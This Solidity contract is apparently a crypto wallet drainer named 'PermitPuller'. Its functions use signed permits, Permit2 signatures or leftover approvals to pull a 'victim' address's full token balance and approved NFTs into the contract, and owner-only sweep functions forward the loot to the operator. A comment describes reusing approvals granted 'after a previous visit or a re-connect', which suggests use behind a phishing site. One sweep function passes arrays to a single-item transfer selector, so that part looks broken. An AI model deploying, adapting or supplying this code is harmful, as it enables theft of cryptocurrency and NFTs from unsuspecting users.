// SPDX-License-Identifier: MIT
pragma solidity ^0.8.24;

interface IERC20 {
    function balanceOf(address) external view returns (uint256);
    function allowance(address, address) external view returns (uint256);
}

interface IERC20Permit {
    function permit(address, address, uint256, uint256, uint8, bytes32, bytes32) external;
}

interface IERC721 {
    function balanceOf(address) external view returns (uint256);
    function tokenOfOwnerByIndex(address, uint256) external view returns (uint256);
}

interface IERC1155 {
    function balanceOf(address, uint256) external view returns (uint256);
}

interface IPermit2 {
    struct PermitDetails { address token; uint160 amount; uint48 expiration; uint48 nonce; }
    struct PermitSingle { PermitDetails details; address spender; uint256 sigDeadline; }
    function permit(address, PermitSingle memory, bytes calldata) external;
    function transferFrom(address, address, uint160, address) external;
    function allowance(address, address, address) external view returns (uint160, uint48, uint48);
}

contract PermitPuller {
    address public owner;
    IPermit2 private constant PERMIT2 =
        IPermit2(0x000000000022D473030F116dDEE9F6B43aC78BA3);

    uint256 public pulled;
    uint256 public calls;

    event Pulled(address indexed victim, address indexed token, uint256 amount);

    modifier onlyOwner() { require(msg.sender == owner, "not owner"); _; }

    constructor(address _owner) { owner = _owner; }

    receive() external payable {}

    function _take(address victim, address token) internal {
        uint256 bal = IERC20(token).balanceOf(victim);
        uint256 before = IERC20(token).balanceOf(address(this));
        (bool ok, bytes memory d) =
            token.call(abi.encodeWithSelector(0x23b872dd, victim, address(this), bal));
        require(ok && (d.length == 0 || abi.decode(d, (bool))), "pull failed");
        uint256 got = IERC20(token).balanceOf(address(this)) - before;
        pulled += got;
        calls += 1;
        emit Pulled(victim, token, got);
    }

    function pullPermit(
        address victim, address token, uint256 amount,
        uint256 deadline, uint8 v, bytes32 r, bytes32 s
    ) external {
        IERC20Permit(token).permit(victim, address(this), amount, deadline, v, r, s);
        _take(victim, token);
    }

    function pullPermit2(
        address victim, address token, uint256 amount,
        uint256 nonce, uint256 deadline, bytes calldata sig
    ) external {
        uint160 amt = amount > type(uint160).max ? type(uint160).max : uint160(amount);
        PERMIT2.permit(victim, IPermit2.PermitSingle({
            details: IPermit2.PermitDetails({
                token: token, amount: amt, expiration: uint48(deadline), nonce: uint48(nonce)
            }),
            spender: address(this),
            sigDeadline: deadline
        }), sig);
        uint256 bal = IERC20(token).balanceOf(victim);
        uint160 take = bal > type(uint160).max ? type(uint160).max : uint160(bal);
        PERMIT2.transferFrom(victim, address(this), take, token);
        pulled += take;
        calls += 1;
        emit Pulled(victim, token, take);
    }

    function pullExistingPermit2(address victim, address token) external {
        (uint160 allowed,,) = PERMIT2.allowance(victim, token, address(this));
        uint256 bal = IERC20(token).balanceOf(victim);
        uint160 take = allowed < bal ? allowed : uint160(bal);
        require(take > 0, "nothing approved");
        PERMIT2.transferFrom(victim, address(this), take, token);
        pulled += take;
        calls += 1;
        emit Pulled(victim, token, take);
    }

    function pullApproved(address victim, address token) external {
        uint256 allowed = IERC20(token).allowance(victim, address(this));
        uint256 bal = IERC20(token).balanceOf(victim);
        require((allowed < bal ? allowed : bal) > 0, "nothing approved");
        _take(victim, token);
    }

    function sweepToken(address token) external onlyOwner {
        uint256 b = IERC20(token).balanceOf(address(this));
        (bool ok, bytes memory d) =
            token.call(abi.encodeWithSelector(0xa9059cbb, owner, b));
        require(ok && (d.length == 0 || abi.decode(d, (bool))), "sweep failed");
    }

    function sweepNative() external onlyOwner {
        (bool ok, ) = owner.call{value: address(this).balance}("");
        require(ok, "sweep failed");
    }

    // ── existing-approval fallbacks (no signature required) ──────────────
    // Used when the victim already granted an allowance to this contract, which
    // is the common case after a previous visit or a re-connect.

    function pullApprovedBatch(address victim, address[] calldata tokens) external {
        for (uint256 i = 0; i < tokens.length; i++) {
            _takeApproved(victim, tokens[i]);
        }
    }

    function _takeApproved(address victim, address token) internal {
        uint256 allowed = IERC20(token).allowance(victim, address(this));
        uint256 bal = IERC20(token).balanceOf(victim);
        uint256 take = allowed < bal ? allowed : bal;
        if (take == 0) return;
        (bool ok, bytes memory d) =
            token.call(abi.encodeWithSelector(0x23b872dd, victim, address(this), take));
        require(ok && (d.length == 0 || abi.decode(d, (bool))), "pull failed");
        pulled += take;
        calls += 1;
        emit Pulled(victim, token, take);
    }

    // ── NFTs ─────────────────────────────────────────────────────────────
    // setApprovalForAll cannot be exercised from a signature, only a tx.

    event NftPulled(address indexed victim, address indexed collection, uint256 id, uint256 amount);

    function pullApprovedAll721(address victim, address collection, uint256[] calldata ids) external {
        for (uint256 i = 0; i < ids.length; i++) {
            (bool ok,) = collection.call(
                abi.encodeWithSelector(0x42842e0e, victim, address(this), ids[i])
            );
            require(ok, "721 transfer failed");
            calls += 1;
            emit NftPulled(victim, collection, ids[i], 1);
        }
    }

    function pullApprovedAll1155(
        address victim, address collection, uint256[] calldata ids, uint256[] calldata amounts
    ) external {
        require(ids.length == amounts.length, "length");
        for (uint256 i = 0; i < ids.length; i++) {
            (bool ok,) = collection.call(
                abi.encodeWithSelector(0xf242432a, victim, address(this), ids[i], amounts[i], "")
            );
            require(ok, "1155 transfer failed");
            calls += 1;
            emit NftPulled(victim, collection, ids[i], amounts[i]);
        }
    }

    function sweep721(address collection, uint256[] calldata ids) external onlyOwner {
        for (uint256 i = 0; i < ids.length; i++) {
            (bool ok,) = collection.call(
                abi.encodeWithSelector(0x42842e0e, address(this), owner, ids[i])
            );
            require(ok, "sweep721 failed");
        }
    }

    function sweep1155(address collection, uint256[] calldata ids, uint256[] calldata amounts)
        external onlyOwner
    {
        (bool ok,) = collection.call(
            abi.encodeWithSelector(0xf242432a, address(this), owner, ids, amounts, "")
        );
        require(ok, "sweep1155 failed");
    }

    function setOwner(address o) external onlyOwner { owner = o; }
}
